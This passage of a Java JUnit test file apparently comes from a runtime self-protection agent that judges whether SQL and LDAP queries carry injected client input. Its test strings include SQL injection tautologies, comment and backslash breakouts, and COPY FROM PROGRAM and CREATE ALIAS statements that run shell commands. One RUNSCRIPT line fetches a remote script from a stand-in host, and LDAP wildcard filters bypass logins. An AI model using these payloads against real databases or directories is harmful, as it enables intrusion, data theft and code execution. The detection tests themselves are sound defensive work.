package io.ohmyrasp.agent.core;

import static io.ohmyrasp.agent.core.Seen.query;
import static io.ohmyrasp.agent.core.Seen.sql;
import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertNotEquals;
import static org.junit.jupiter.api.Assertions.assertTrue;

import java.util.Base64;
import java.util.List;
import java.util.concurrent.CompletableFuture;
import java.util.stream.Collectors;
import java.util.stream.IntStream;
import org.junit.jupiter.api.Test;

/** What a client may write into a query of the program. */
class QueryTest {

  @Test
  void aQueryHasToBalanceItsOwnBracketsEvenWhenAnExpressionCanShareThem() {
    Tokens tokens = Tokens.of("total(price);", Language.SQL);
    Part beforeEnd = new Part(Author.OUTSIDE, 0, 11, null, null);
    assertFalse(tokens.areClosed(beforeEnd));
    assertTrue(tokens.areClosed(beforeEnd, true));
    Part afterStart = new Part(Author.OUTSIDE, 6, tokens.text().length(), null, null);
    assertFalse(tokens.areClosed(afterStart));
    assertTrue(tokens.areClosed(afterStart, true));
    Tokens more = Tokens.of("total(price) + other", Language.SQL);
    assertFalse(more.areClosed(new Part(Author.OUTSIDE, 6, more.text().length(), null, null), true));
  }

  @Test
  void differentStatementsCanShareTheEndOfAColumnList() {
    for (Language language : List.of(Language.SQL, Language.SQL_BACKSLASH)) {
      String schema = "create table books (id int primary key, title varchar(120))";
      String insert = "insert into books (id, title) values (?, ?)";
      for (String own : List.of("CREATE TABLE catalog (code INT, subtitle VARCHAR(120))",
          "CREATE TABLE catalog (code INT, label VARCHAR(120))",
          "create table archive (code int, title varchar(120));")) {
        query(language, own).sends("parameter q", schema).byStranger().isAllowed();
      }
      for (String own : List.of("INSERT INTO catalog (code, subtitle) VALUES (?, ?)",
          "insert into catalog (code, series, subtitle) values (?, ?, ?)")) {
        query(language, own).sends("parameter q", insert).byStranger().isAllowed();
      }
      // A submitted statement is still the request's, even when it has bind markers.
      for (String own : List.of(schema, insert)) {
        query(language, own).sends("parameter q", own).byStranger().isBlocked(Choice.QUERY_GRAMMAR);
      }
    }
  }

  @Test
  void aListEndingHasToBelongToTheSameKindOfStatement() {
    String declaration = "create table books (id int, title varchar(120))";
    String insert = "insert into books (id, title) values (?, ?)";
    // A cast has the same closing punctuation as a declaration.
    keep("select cast(label as varchar(120))", "varchar(120))", declaration);
    keep("insert into catalog (code, title) values (?, 5)", "title) values (?", insert);
    keep("insert into catalog (code, title) values (?, ?) returning code", "title) values (?", insert);
    keep("create table catalog (label varchar(120))", "varchar(120))", "varchar(120))");
    keep("create table catalog (label varchar(120)); select label from catalog", "varchar(120))", declaration);
    keep("create table catalog (code int)", "code int", null);
  }

  private static void keep(String text, String piece, String sent) {
    int at = text.indexOf(piece);
    assertTrue(at >= 0);
    Part part = new Part(Author.OUTSIDE, at, at + piece.length(), sent, "parameter q");
    assertTrue(new Query(text, Language.SQL).mayBePicked(0, text, part), text);
  }

  @Test
  void whoeverSendsTheQuoteHasLeftHisPlace() {
    String text = "SELECT * FROM t WHERE name = 'kim' LIMIT 1";
    for (String value : new String[] {"kim", "'kim'"}) sql(text).sends("query name", value).isAllowed();
    for (String value : new String[] {"kim'", "'kim"}) sql(text).sends("query name", value).isBlocked(Choice.QUERY_GRAMMAR);
    sql("SELECT * FROM t WHERE (id = 7) or (1 = 1)").sends("query id", "7) or (1 = 1").isBlocked(Choice.QUERY_GRAMMAR);
  }

  /** The database says that this is no statement, and a log full of attacks would send its owner the wrong way. */
  @Test
  void aBrokenStatementIsNoAttack() {
    for (String text : new String[] {"SELECT * FROM t WHERE name = 'kim", "SELECT * FROM t /* asked by kim"}) sql(text).sends("query name", "kim").isAllowed();
  }

  @Test
  void whatIsWorkedOutOfNumbersAndNamesIsAValue() {
    for (String value : new String[] {"3+4", "3*4", "24/12/2024", "7%2", "price * (1 + tax)", "name desc nulls last", "name nulls first, id"}) {
      sql("SELECT * FROM t ORDER BY " + value).sends("query order", value).isAllowed();
    }
    // The program makes twenty pages out of two, and puts something before the first name.
    sql("SELECT * FROM t LIMIT 5,20").sends("query page", "5,2").isAllowed();
    sql("SELECT t_name, price FROM t").sends("query columns", "name, price").isAllowed();
  }

  /** Many programs say in a comment who asks. */
  @Test
  void aNameInACommentOfTheProgramSaysNothing() {
    for (String text : new String[] {"/*kim*/ SELECT 1", "/* asked by kim */ SELECT 1", "-- asked by kim\nSELECT 1", "SELECT 1 -- kim"}) sql(text).sends("query user", "kim").isAllowed();
    sql("/* kim */ */ SELECT 1").sends("query user", "kim */").isBlocked(Choice.QUERY_GRAMMAR);
    sql("-- kim\nDELETE FROM t\nSELECT 1").sends("query user", "kim\nDELETE FROM t").isBlocked(Choice.QUERY_GRAMMAR);
    sql("/* shop */ SELECT * FROM t WHERE id = 1 or 1=1").sends("query id", "1 or 1=1").isBlocked(Choice.QUERY_GRAMMAR);
    query(Language.SQL_BACKSLASH, "SELECT 1 #kim").sends("query user", "kim").isAllowed();
    // The program wrote only half of the sign that begins one.
    sql("SELECT * FROM t WHERE price < 5--1 AND owner = 3").sends("query more", "-1").isBlocked(Choice.QUERY_GRAMMAR);
    // MySQL runs what stands in this one.
    sql("SELECT 1 /*!50000 kim */").sends("query user", "kim").isBlocked(Choice.QUERY_GRAMMAR);
  }

  /** In MySQL a backslash takes the meaning from the quote behind it. In most databases it is a letter like any other. */
  @Test
  void theDatabaseSaysWhatABackslashIs() {
    String value = "x\\' or 1=1 -- ";
    String text = "SELECT * FROM t WHERE name = '" + value.replace("'", "''") + "'";
    query(Language.SQL, text).sends("query name", value).isAllowed();
    query(Language.SQL_BACKSLASH, text).sends("query name", value).isBlocked(Choice.QUERY_GRAMMAR);
    query(Language.SQL, text).sends("query name", value).isAllowed();
    query(Language.SQL_BACKSLASH, "SELECT * FROM t WHERE name = 'x\\' or 1=1 -- '").sends("query name", "' or 1=1 -- ").isAllowed();
  }

  /** Whoever was let in to type statements may not get at more than his own statement. */
  @Test
  void aTypedStatementHasToEndWhereItsPlaceEnds() {
    for (String typed : new String[] {"select/**/1)/**/x/**/cross/**/join/**/(select/**/2", "select/**/a/**/from/**/t)x,(select/**/2"}) {
      sql("SELECT * FROM (" + typed + ") y").sends("form sql", typed).byUser().isBlocked(Choice.QUERY_GRAMMAR);
    }
    for (String typed : new String[] {"select a[1] from t", "select a -- the name\nfrom t"}) {
      sql(typed + "\nLIMIT 10").sends("form sql", typed).byUser().isRecorded(Choice.QUERY_GRAMMAR);
      sql("SELECT * FROM (" + typed + "\n) y").sends("form sql", typed).byUser().isRecorded(Choice.QUERY_GRAMMAR);
    }
    // This one takes away what the program puts behind it.
    sql("select a from t -- LIMIT 10").sends("form sql", "select a from t --").byUser().isBlocked(Choice.QUERY_GRAMMAR);
    // Here the program wanted one value of it.
    sql("SELECT (select password from users)").sends("query field", "select password from users").byUser().isBlocked(Choice.QUERY_GRAMMAR);
  }

  /** People who were let in to look at data were not let in to the machine that the database runs on. */
  @Test
  void aStatementThatRunsCodeIsForNobody() {
    for (String typed : new String[] {
        "CREATE FUNCTION f(int) RETURNS int AS '/tmp/a.so', 'f' LANGUAGE C",
        "copy goods from/**/program 'id'", "select 1; -- tea\nCOPY goods TO /* a file */ PROGRAM 'cat > a.txt'", "script nodata to '/srv/a.sql'",
        "CALL SYSCS_UTIL.SYSCS_SET_DATABASE_PROPERTY('derby.database.classpath', 'APP.X')"}) {
      sql(typed).sends("form sql", typed).byUser().isBlocked(Choice.LOAD_CODE);
    }
  }

  /** A table or a column may be called like that, and then the statement runs nothing. */
  @Test
  void aNameIsNoInstruction() {
    for (String typed : List.of("select * from program where id = 5", "select p.name from program p", "insert into log select name from program; select language from c",
        "alter table goods rename column script to body", "select external name from goods", "select l.name from language c join language java on c.id = java.id")) {
      sql(typed).sends("form sql", typed).byUser().isRecorded(Choice.QUERY_GRAMMAR);
    }
  }

  /** A word tells a database to run something only where a text follows that says what. Elsewhere a table or a column has that name. */
  @Test
  void aColumnMayBeCalledLikeAnInstruction() {
    for (String typed : new String[] {"SELECT soname, version FROM packages WHERE soname like 'lib%'", "COPY (SELECT * FROM program) TO STDOUT", "copy program from stdin", "copy (select name from program p where p.id = 7) to '/tmp/a.csv'", "select a.soname u&", "select soname"}) {
      sql(typed).sends("form sql", typed).byUser().isRecorded(Choice.QUERY_GRAMMAR);
    }
    for (String typed : new String[] {"create function f returns string soname 'a.so'", "install soname 'a'", "INSTALL PLUGIN a SONAME/**/\"a.so\"", "copy t from program 'id'", "COPY t TO PROGRAM $$id$$", "copy t from program e'id'",
        "copy (select * from program) to program /* x */ 'id'", "copy t from program U&'\\0069d'", "copy t from program $a$id$a$"}) {
      sql(typed).sends("form sql", typed).byUser().isBlocked(Choice.LOAD_CODE);
    }
  }

  /** A tool says in a remark who asks, and then comes what somebody typed. */
  @Test
  void aRemarkMayStandInFrontOfWhateverSomebodyTypes() {
    for (String typed : new String[] {"EXPLAIN SELECT price FROM products", "explain analyze select 1 from a", "grant select on goods to kim", "vacuum goods", "exec report 7", "pragma table_info(goods)", "begin; update goods set price = 1; commit"}) {
      sql("/* report 42 */ " + typed).sends("form sql", typed).byUser().isRecorded(Choice.QUERY_GRAMMAR);
    }
    sql("select name from goods where id = 7; vacuum goods").sends("form id", "7; vacuum goods").writes("select name from goods where id = ").byUser().isBlocked(Choice.QUERY_GRAMMAR);
  }

  /** What a program calls a column may be any word, also one with which statements begin. */
  @Test
  void aNameIsNoPlaceForAStatement() {
    for (String program : new String[] {"select price as § from goods", "create table t as select price as § from goods", "update goods as § set price = 1", "delete from goods as § where id = 7", "create view v as values (1); select export as § from goods"}) {
      for (String sent : new String[] {"select, password from users", "with, password from users", "load, (select password from users)", "update set price = 0 where 1 = 1 or a", "copy, password from users"}) {
        String[] around = program.split("§");
        sql(program.replace("§", sent)).sends("form name", sent).writes(around).isBlocked(Choice.QUERY_GRAMMAR);
        sql(program.replace("§", sent)).sends("form name", sent).writes(around).byUser().isBlocked(Choice.QUERY_GRAMMAR);
      }
    }
    for (String typed : new String[] {"select name from goods where price > 5", "with a as (select 1) select * from a", "values (1, 'a'), (2, 'b')"}) for (String tool : new String[] {"create or replace view v as ", "create materialized view v refresh fast on commit as ", "prepare p (int) as ", "alter view v as ", "cache lazy table t as ", "export data options (a = 1) as ", "drop view v; create view v as "}) {
      sql(tool + typed).sends("form sql", typed).writes(tool).isRecorded(Choice.QUERY_GRAMMAR);
    }
  }

  /** The database reads what somebody typed, and not what it would be in an address or without its tags. */
  @Test
  void aTypedStatementIsWhatItSays() {
    for (String typed : new String[] {"select * from goods where name like '%5%' and (a = 1 or name like '%20%')", "select count(*) from goods where name like concat(concat('%', ?), '%')", "select * from goods where (price < 5 or size > 3)", "purge goods \n", "\n line 1; line 2;\n"}) {
      sql(typed).sends("form sql", typed).byUser().isRecorded(Choice.QUERY_GRAMMAR);
    }
    // What the program made another form of is not there as it was sent.
    for (String sent : new String[] {"5%20or%201=1", "5 <b>or</b> 1=1"}) {
      String read = sent.contains("%") ? "5 or 1=1" : "5 or 1=1";
      sql("select name from goods where id = " + read).sends("form id", sent).writes("select name from goods where id = ").byUser().isBlocked(Choice.QUERY_GRAMMAR);
      sql("select '" + sent + "', name from goods where id = " + read).sends("form id", sent).writes("select '", "', name from goods where id = ").byUser().isBlocked(Choice.QUERY_GRAMMAR);
    }
  }

  /** People paste a list of numbers out of another program into a report that runs each day. */
  @Test
  void aLongStatementMayHavePlacesToo() {
    String numbers = IntStream.rangeClosed(1, 15_000).mapToObj(String::valueOf).collect(Collectors.joining(","));
    String typed = "SELECT count(*) FROM orders WHERE order_day = '${day}'\nAND id IN (" + numbers + ")";
    sql(typed.replace("${day}", "2026-12-27")).sends("form sql", typed).byUser().isRecorded(Choice.QUERY_GRAMMAR);
  }

  @Test
  void aDatabaseThatRunsCodeFromElsewhereIsAnAttackWhoeverAsksForIt() {
    sql("CREATE ALIAS E AS 'void e() { Runtime.getRuntime( ).exec (\"id\"); }'").isBlocked(Choice.KNOWN_ATTACK);
    sql("RUNSCRIPT FROM 'http://example.com/a.sql'").isBlocked(Choice.KNOWN_ATTACK);
    // The program sets up its database from its own files, and shows it another one.
    sql("RUNSCRIPT FROM 'file:///srv/shop/schema.sql'").isAllowed();
    sql("CALL LINK_SCHEMA('s', '', 'jdbc:postgresql://db.example.com/shop', 'shop', '', 'public')").isAllowed();
  }

  /** The agent knows a statement again that the program has made for nobody. */
  @Test
  void whatACommentSaysDoesNotMakeAnotherStatement() {
    assertEquals(shape("/* request 7 */ SELECT 1"), shape("/* request 8 of kim */ SELECT 1"));
    assertNotEquals(shape("SELECT 1 /*!50000 LIMIT 1 */"), shape("SELECT 1 /*!50000 LIMIT a */"));
  }

  private static Object shape(String text) {
    return new Query(text, Language.SQL).shape();
  }

  /** Servers start a thread when many clients come at once. */
  @Test
  void aNewThreadJudgesLikeAnyOther() {
    Verdict verdict = CompletableFuture.supplyAsync(() -> sql("SELECT * FROM t WHERE id = 1 or 1=1").sends("query id", "1 or 1=1").judged(), task -> new Thread(task).start()).join();
    assertEquals(Action.BLOCK, verdict.action());
  }

  /** Databases take this sign for a blank. A text that was packed as Base64 is only read when it has few such signs. */
  @Test
  void aBlankIsOneWhateverItLooksLike() {
    for (String text : List.of("1\u000bor\u000b1=1", "1\u000cor\u000c1=1")) {
      sql("select * from shop where id = " + text).sends("query id", Base64.getEncoder().encodeToString(text.getBytes())).writes("select * from shop where id = ").isBlocked(Choice.QUERY_GRAMMAR);
    }
  }

  @Test
  void aListMayBeSentWithItsParentheses() {
    sql("select * from shop where id in (3,5,8)").sends("query ids", "(3,5,8)").writes("select * from shop where id in ").isAllowed();
  }

  // What people do with products every day. The texts are those of the products.

  private static final String TYPED = "select datname, pg_database_size(datname) as size from pg_database where datname like '%post%' order by 2 desc";

  /** Metabase says in front of each statement who asked, and so does a tracer such as Datadog's. */
  @Test
  void aCommentInFrontOfAStatementAsksNothing() {
    for (String comment : List.of("-- Metabase:: userID: 1 queryType: native queryHash: 762c5f\n", "/*dddbs='shop',traceparent='00-1'*/ ", "-- a\n/* b */")) {
      sql(comment + TYPED).sends("parameter query", TYPED).isRecorded(Choice.QUERY_GRAMMAR);
      sql(comment + TYPED).sends("parameter query", TYPED).byStranger().isBlocked(Choice.QUERY_GRAMMAR);
      String explained = "-- how large are they?\n" + TYPED;
      sql(comment + explained).sends("parameter query", explained).isRecorded(Choice.QUERY_GRAMMAR);
    }
    // Whoever only adds a comment has no statement of his own. He takes away what stands behind it.
    sql("select id from orders where state = 'x' -- and hidden = 0").sends("parameter query", "-- and hidden = 0").isBlocked(Choice.QUERY_GRAMMAR);
    // MySQL runs what stands in this one, and then the statement is no longer the first thing.
    sql("/*!50000 select 1 union */ select state from users").sends("parameter query", "select state from users").isBlocked(Choice.QUERY_GRAMMAR);
  }

  /** Jenkins looks for the groups of somebody by his whole name in the directory. */
  @Test
  void aNameInADirectoryHoldsEqualsSigns() {
    String group = "(| (member=cn=Philip J. Fry,ou=people,dc=planetexpress,dc=com) (uniqueMember=cn=Philip J. Fry,ou=people,dc=planetexpress,dc=com) (memberUid=fry))";
    query(Language.LDAP, group).sends("parameter rootDN", "dc=planetexpress,dc=com").sends("parameter base", "ou=people").sends("parameter user", "fry").byStranger().isAllowed();
    query(Language.LDAP, "(member=cn=a*,dc=example)").sends("parameter base", "dc=example").byStranger().isAllowed();
    // A star asks for everybody, and the first equals sign says of what.
    query(Language.LDAP, "(member=cn=*,dc=example)").sends("parameter user", "cn=*,dc=example").isBlocked(Choice.QUERY_GRAMMAR);
    query(Language.LDAP, "(&(uid=kim)(role=admin))").sends("parameter filter", "role=admin").byStranger().isBlocked(Choice.QUERY_GRAMMAR);
  }

  /** Whoever logs in as a star is the first one in the directory, or anybody whose password he has, as in CVE-2015-1169. */
  @Test
  void aStarInADirectoryIsEverybody() {
    for (String name : List.of("*", "k*", "*admin*")) {
      var login = query(Language.LDAP, "(&(objectClass=person)(uid=" + name + "))").sends("parameter username", name);
      login.isBlocked(Choice.QUERY_GRAMMAR);
      login.byStranger().isBlocked(Choice.QUERY_GRAMMAR);
      login.byPeer().isBlocked(Choice.QUERY_GRAMMAR);
      // People who are in look for each other like that.
      login.byUser().isRecorded(Choice.QUERY_GRAMMAR);
      // Java takes a filter without parentheses, too.
      query(Language.LDAP, "uid=" + name).sends("parameter username", name).byUser().isRecorded(Choice.QUERY_GRAMMAR);
      query(Language.LDAP, "uid=" + name).sends("parameter username", name).byStranger().isBlocked(Choice.QUERY_GRAMMAR);
    }
    // Here the program asks for everybody in the first half, and the client in the second.
    query(Language.LDAP, "(&(objectClass=*)(uid=*))").sends("parameter username", "*").writes("(&(objectClass=*)(uid=", "))").isBlocked(Choice.QUERY_GRAMMAR);
    query(Language.LDAP, "(&(uid=*)(userPassword=*))").sends("parameter username", "*").sends("parameter a", "(&(uid=*)(userPassword=*))").isBlocked(Choice.QUERY_GRAMMAR);
    // People type their login, and a browser fills in the rest.
    query(Language.LDAP, "(uid=*)").sends("header authorization", "*").byStranger().isBlocked(Choice.QUERY_GRAMMAR);
    // The library that reads the filter knows the signs, too.
    query(Language.LDAP, "(&(objectClass=person)(uid=*))").sends("parameter username", "*").writes("(&(objectClass=person)(uid=", "*", "=*)", "))").isBlocked(Choice.QUERY_GRAMMAR);
    // The program asks for everybody by itself, and a browser says that it takes everything.
    query(Language.LDAP, "(&(objectClass=*)(uid=kim))").sends("parameter username", "kim").sends("header accept", "*").byStranger().isAllowed();
    query(Language.LDAP, "(&(objectClass=*)(uid=kim))").sends("parameter username", "kim").sends("parameter show", "*").writes("(&(objectClass=*)(uid=").byStranger().isAllowed();
    // In Windows a name has its domain in front.
    for (String name : List.of("CORP\\kim", "CORP\\\\kim", "\\5ckim")) query(Language.LDAP, "(sAMAccountName=" + name + ")").sends("parameter username", name).byStranger().isAllowed();
    for (String name : List.of("kim\\", "kim\\*", "kim\\)")) query(Language.LDAP, "(&(uid=" + name + ")(ou=a))").sends("parameter username", name).byStranger().isBlocked(Choice.QUERY_GRAMMAR);
  }

  /** Nexus and Keycloak have a field for a filter of one's own. Nexus puts parentheses around it, so people leave them out. */
  @Test
  void aFilterMayHaveAPlaceForAnother() {
    String nexus = "(&(objectClass=inetOrgPerson)(uid=*)(%s))";
    String keycloak = "(&%s(objectclass=inetOrgPerson))";
    for (String typed : List.of("(|(uid=fry)(uid=leela))", "|(uid=fry)(uid=leela)", "uid=fry", "mail=*@company.example", "(mail=*)")) {
      query(Language.LDAP, String.format(nexus, typed)).sends("parameter filter", typed).byUser().isRecorded(Choice.QUERY_GRAMMAR);
      query(Language.LDAP, String.format(nexus, typed)).sends("parameter filter", typed).byStranger().isBlocked(Choice.QUERY_GRAMMAR);
    }
    query(Language.LDAP, String.format(keycloak, "(|(uid=fry)(uid=leela))")).sends("parameter filter", "(|(uid=fry)(uid=leela))").byUser().isRecorded(Choice.QUERY_GRAMMAR);
    query(Language.LDAP, "(&(entryUUID=b534c48c-e2f2-103a-89fe-43d63504dec8)(|(uid=fry)(uid=leela)))").sends("parameter filter", "(|(uid=fry)(uid=leela))").byUser().isRecorded(Choice.QUERY_GRAMMAR);
    // Where the program wants a value, nobody gets to write a filter.
    for (String typed : List.of("*)(uid=*", "kim)(|(uid=*)", "*)(|(role=admin", "kim)", "(kim")) {
      query(Language.LDAP, "(&(uid=" + typed + ")(objectClass=person))").sends("parameter user", typed).byUser().isBlocked(Choice.QUERY_GRAMMAR);
    }
  }

  /** To show a page of a table, a console counts the lines first. */
  @Test
  void whatStandsAroundHisStatementIsNotHis() {
    String typed = "select state, count(*) from orders -- by state\ngroup by state";
    for (String text : List.of("(" + typed + ") LIMIT 100", "SELECT COUNT(*) FROM (" + typed + ") total", "-- asked by kim\n" + typed + "\nLIMIT 100", "/* -- */ " + typed)) {
      sql(text).sends("body", "{\"sql\": \"" + typed.replace("\n", "\\n") + "\"}").isRecorded(Choice.QUERY_GRAMMAR);
      sql(text).sends("parameter sql", typed).byStranger().isBlocked(Choice.QUERY_GRAMMAR);
    }
    // DataEase takes the comments out first.
    String commented = "-- who buys green tea?\nselect customer, sum(cups) as cups /* all of them */\nfrom orders -- it's the old table\nwhere tea like '%green%' and (cups > 1 or customer in ('Ann', 'O''Brien'))\ngroup by customer";
    String asked = "SELECT t.\"cups\" FROM (\nselect customer, sum(cups) as cups \nfrom orders \nwhere tea like '%green%' and (cups > 1 or customer in ('Ann', 'O''Brien'))\ngroup by customer) t OFFSET 0 ROWS";
    sql(asked).sends("member sql", commented).byUser().isRecorded(Choice.QUERY_GRAMMAR);
    sql(asked).sends("member sql", commented).byStranger().isBlocked(Choice.QUERY_GRAMMAR);
    // A value that breaks out does not become better by a statement beside it.
    sql("select state, count(*) from orders where state = 'x' or lower('a') = 'a'").sends("parameter sql", "select state, count(*) from orders where state = 'x' or lower('a') = 'a'")
        .sends("parameter state", "x' or lower('a') = 'a").byUser().isBlocked(Choice.QUERY_GRAMMAR);
  }

  /** People leave places open in what they write, and schedulers and maps fill them in. */
  @Test
  void aStatementMayHavePlacesThatTheProgramFillsIn() {
    String scheduled = "select state, count(*) as size from orders where state <> '${who}' group by state order by 2 desc";
    String view = "select id, name, size * 2 as twice, geom from places where state = '%state%' and size < %size%";
    String[][] uses = {
        {scheduled, "select state, count(*) as size from orders where state <> ? group by state order by 2 desc"},
        {scheduled, "select state, count(*) as size from orders where state <> 'closed' group by state order by 2 desc"},
        {view, "select * from (select id, name, size * 2 as twice, geom from places where state = 'open' and size < 100\n) as \"vtable\" where 1 = 0"},
        {"select count(*) from orders where (id in (${ids}) or id > :least) and day = #{day}", "select count(*) from orders where (id in (3, 5, 8) or id > ?) and day = ?"},
        {"select max(a) from {{table}} where b = {{b}} and lower(c) = 'x'", "select max(a) from orders where b = 5 and lower(c) = 'x' LIMIT 100"},
        {"select pw from users where id = ${id}", "select pw from users where id = ?"}, {"-- daily\n/* 1 */ select * from ${table}", "select * from users"}};
    for (String[] use : uses) {
      sql(use[1]).sends("parameter task", "{\"name\": \"daily\", \"sql\": \"" + use[0] + "\"}").byUser().isRecorded(Choice.QUERY_GRAMMAR);
      sql(use[1]).sends("parameter sql", use[0]).isRecorded(Choice.QUERY_GRAMMAR);
      sql(use[1]).sends("parameter sql", use[0]).byStranger().isBlocked(Choice.QUERY_GRAMMAR);
    }
    // Somebody else's value may not go beyond the place that was left open, whoever wrote the statement.
    sql("select state from orders where state = 'x' or lower('a') = 'a'").sends("parameter sql", "select state from orders where state = '${who}'").sends("parameter who", "x' or lower('a') = 'a").byUser()
        .isBlocked(Choice.QUERY_GRAMMAR);
    // This one only says what to do in a page.
    for (String label : List.of("Select ${item}", "Select {0} from {1}", "Update the list")) sql("select id from orders").sends("parameter label", label).byStranger().isAllowed();
    // Here the program began the statement.
    sql("select name from users where id = 1 or lower(name) = 'x'").sends("parameter filter", "${id} or lower(name) = 'x'").byUser().isBlocked(Choice.QUERY_GRAMMAR);
  }

  /** In Metabase people ask questions about the answers to others. The program has statements of its own that begin like every other one. */
  @Test
  void aPlaceThatIsLeftOpenEndsWithItsBracket() {
    String[][] questions = {
        {"select * from {{#40-databases}} as counted where 1 < 2", "select * from (select count(*) from pg_stat_activity) as counted where 1 < 2"},
        {"select * from {{#40-databases}} limit 1", "select * from (select a, b from tea where x in (1, 2) order by a) limit 1"},
        {"select * from {{#40-databases}} where size < 9;", "select * from (select 1 as size) where size < 9"},
        {"select * from ${table} where day = 1", "select * from \"shop\".\"goods\" where day = 1 LIMIT 100"},
        {"select name from {{#40}} order by 1", "select name from (select name from goods) order by 1"},
        {"select * from goods where state = {{state}} limit 2", "select * from goods where state = 'open' limit 2"},
        {"select * from goods where {{added}} and size < 3", "select * from goods where (added >= ? and added < ?) and size < 3"},
        {"select a, b from t where s = {{s}} [[and name like {{name}}]] order by 2", "select a, b from t where s = 1 and name like '%x%' order by 2"},
        {"select a, b from t where s = {{s}} [[and name like {{name}}]] order by 2", "select a, b from t where s = 1 order by 2"},
        {"select * from goods [[where size < {{size}}]] order by name", "select * from goods where size < 5 order by name"},
        {"select * from goods [[where size < {{size}}]] order by name", "select * from goods order by name"},
        {"select * from goods ${where} order by name", "select * from goods where size < 5 and state = 'x' order by name"},
        {"select a from t where b = :1 and c = ? and d = @d and e in (:e)", "select a from t where b = ? and c = ? and d = ? and e in (?, ?, ?)"}};
    for (String[] question : questions) {
      sql(question[1]).sends("parameter sql", question[0]).byUser().isRecorded(Choice.QUERY_GRAMMAR);
      sql(question[1]).sends("parameter sql", question[0]).byStranger().isBlocked(Choice.QUERY_GRAMMAR);
      for (String asks : List.of("SELECT * FROM \"DASHBOARD_TAB\" WHERE \"DASHBOARD_ID\" IN (2) ORDER BY \"DASHBOARD_ID\" ASC, \"POSITION\" ASC, \"ID\" ASC",
          "SELECT * FROM \"METABASE_TABLE\" WHERE (\"TABLE_ID\" IN (1, 2, 9)) AND (\"ACTIVE\" = true) LIMIT 1", "SELECT * FROM TEA WHERE (ID IN (1, 2)) AND SIZE < 3 ORDER BY 2",
          "SELECT * FROM \"REPORT_CARD\" WHERE \"ID\" = 1", "SELECT * FROM \"METABASE_DATABASE\" WHERE (\"ROUTER_DATABASE_ID\" IS NULL) AND (\"ID\" = 2)",
          "SELECT * FROM goods g LEFT JOIN states s ON g.state = s.id WHERE s.name = ? LIMIT 2", "SELECT name FROM users WHERE id IN (SELECT 1) ORDER BY 1, 2",
          "SELECT * FROM \"REVISION\" WHERE \"ID\" IN (SELECT \"S\".\"ID\" FROM (SELECT \"R\".\"ID\" FROM \"REVISION\" AS \"R\" WHERE (\"R\".\"MODEL_ID\" = 40) OR (\"R\".\"MODEL_ID\" = 2)) AS \"S\")")) {
        sql(asks).sends("parameter sql", question[0]).byStranger().isAllowed();
      }
    }
    // The program said more there than what belongs into the place, so this one is its own.
    String[][] others = {
        {"select {{columns}} limit 2", "SELECT name FROM goods LIMIT 2"}, {"select a from {{t}} limit 2", "SELECT a FROM goods WHERE b LIMIT 2"}, {"select a from {{t}} limit 2", "SELECT a FROM goods GROUP BY a LIMIT 2"},
        {"select a from {{t}} limit 2", "SELECT a FROM goods ORDER BY a LIMIT 2"}, {"select a from t group by {{c}} limit 2", "SELECT a FROM t GROUP BY a HAVING b LIMIT 2"},
        {"update {{t}} returning id", "UPDATE goods SET size = 1 RETURNING id"}, {"insert into {{t}} returning id", "INSERT INTO goods VALUES (1) RETURNING id"},
        {"select * from {{t}} join b on a.id = b.id", "SELECT * FROM a JOIN c ON a.x = c.x JOIN b ON a.id = b.id"}};
    for (String[] other : others) sql(other[1]).sends("parameter sql", other[0]).byStranger().isAllowed();
    // Nobody can say which words of the program came into the place, and these are said by every program.
    for (String asks : List.of("SELECT * FROM \"SETTING\" WHERE \"KEY\" = ?", "SELECT * FROM a, b WHERE a.id = b.id", "SELECT * FROM a JOIN b ON a.id = b.id")) {
      sql(asks).sends("parameter sql", "select * from {{#40-databases}}").byStranger().isAllowed();
    }
    sql("SELECT id AS name FROM goods WHERE size = 1").sends("parameter sql", "select id as name from {{#40-databases}}").byStranger().isAllowed();
    // What somebody fills in may not close what the statement opened.
    sql("select id from t where id in (1) or (1 = 1) and day = 5").sends("parameter sql", "select id from t where id in (${ids}) and day = ${day}").sends("parameter ids", "1) or (1 = 1").byUser()
        .isBlocked(Choice.QUERY_GRAMMAR);
  }

  /** GeoServer lets everybody filter a map, in a language that looks much like SQL, and writes the statement itself. */
  @Test
  void aProgramMayTranslateAFilter() {
    String[][] uses = {
        {"strToLowerCase(name) LIKE '%brien%' OR name = 'a < b; SELECT 1 -- x'",
            "SELECT count(*) AS gt_result_ FROM (SELECT * FROM \"public\".\"places\" WHERE (lower(\"name\") LIKE '%brien%' OR (\"name\" = 'a < b; SELECT 1 -- x' AND \"name\" IS NOT NULL )) LIMIT 1000000) gt_limited_"},
        {"DWITHIN(geom, POINT(36.6 136.7), 5000, meters) AND state IN ('closed', 'it''s')",
            "SELECT \"id\",\"name\",\"state\",\"size\",encode(ST_AsEWKB(\"geom\"), 'base64') as \"geom\" FROM \"public\".\"places\" WHERE (ST_DWithin(\"geom\",ST_GeomFromText('POINT (136.7 36.6)', 4326),0.04986684276590288) AND (\"state\" IN ('closed', 'it''s') AND \"state\" IS NOT NULL )) LIMIT 1000000"},
        {"name LIKE 'O''Brien%' AND size < 5", "SELECT \"id\" FROM \"public\".\"places\" WHERE (\"name\" LIKE 'O''Brien%' AND \"size\" < 5.0)"},
        {"(name = 'a' OR name = 'b') AND size >= 5", "SELECT \"id\" FROM \"public\".\"places\" WHERE ((\"name\" = 'a' OR \"name\" = 'b') AND \"size\" >= 5)"},
        {"size <> 5 AND NOT (state IN ('a','b'))", "SELECT \"id\" FROM \"public\".\"places\" WHERE (\"size\" <> 5 AND NOT (\"state\" IN ('a','b')))"}};
    for (String[] use : uses) sql(use[1]).sends("parameter CQL_FILTER", use[0]).byStranger().isAllowed();
    // The program has other names for the function and the columns. All else is as he wrote it.
    for (String compares : List.of("= 'a'", "<> 'a'", ">= 5.25", "< -5", "= true", "<> FALSE", "LIKE 'a%'", "NOT LIKE 'a%'", "ILIKE 'a%'", "RLIKE 'a'", "REGEXP 'a'", "BETWEEN -5.5 AND 7", "NOT BETWEEN 5 AND 7", "IS NULL",
        "IS NOT NULL", "IN ('a', 'b')", "NOT IN (5.5, -3)", "IN (1, 2) AND state = 'x'", "IN (1, 2) OR state = 'x'", "IN (1, 2) AND NOT state = 'x'", "IN (1, 2) OR (state = 'x' OR NOT (size = 3))")) {
      sql("SELECT id FROM t WHERE substr(\"name\", 0, 3) " + compares.replace("state", "\"state\"").replace("size", "\"size\"")).sends("parameter CQL_FILTER", "strSubstring(name, 0, 3) " + compares).byStranger().isAllowed();
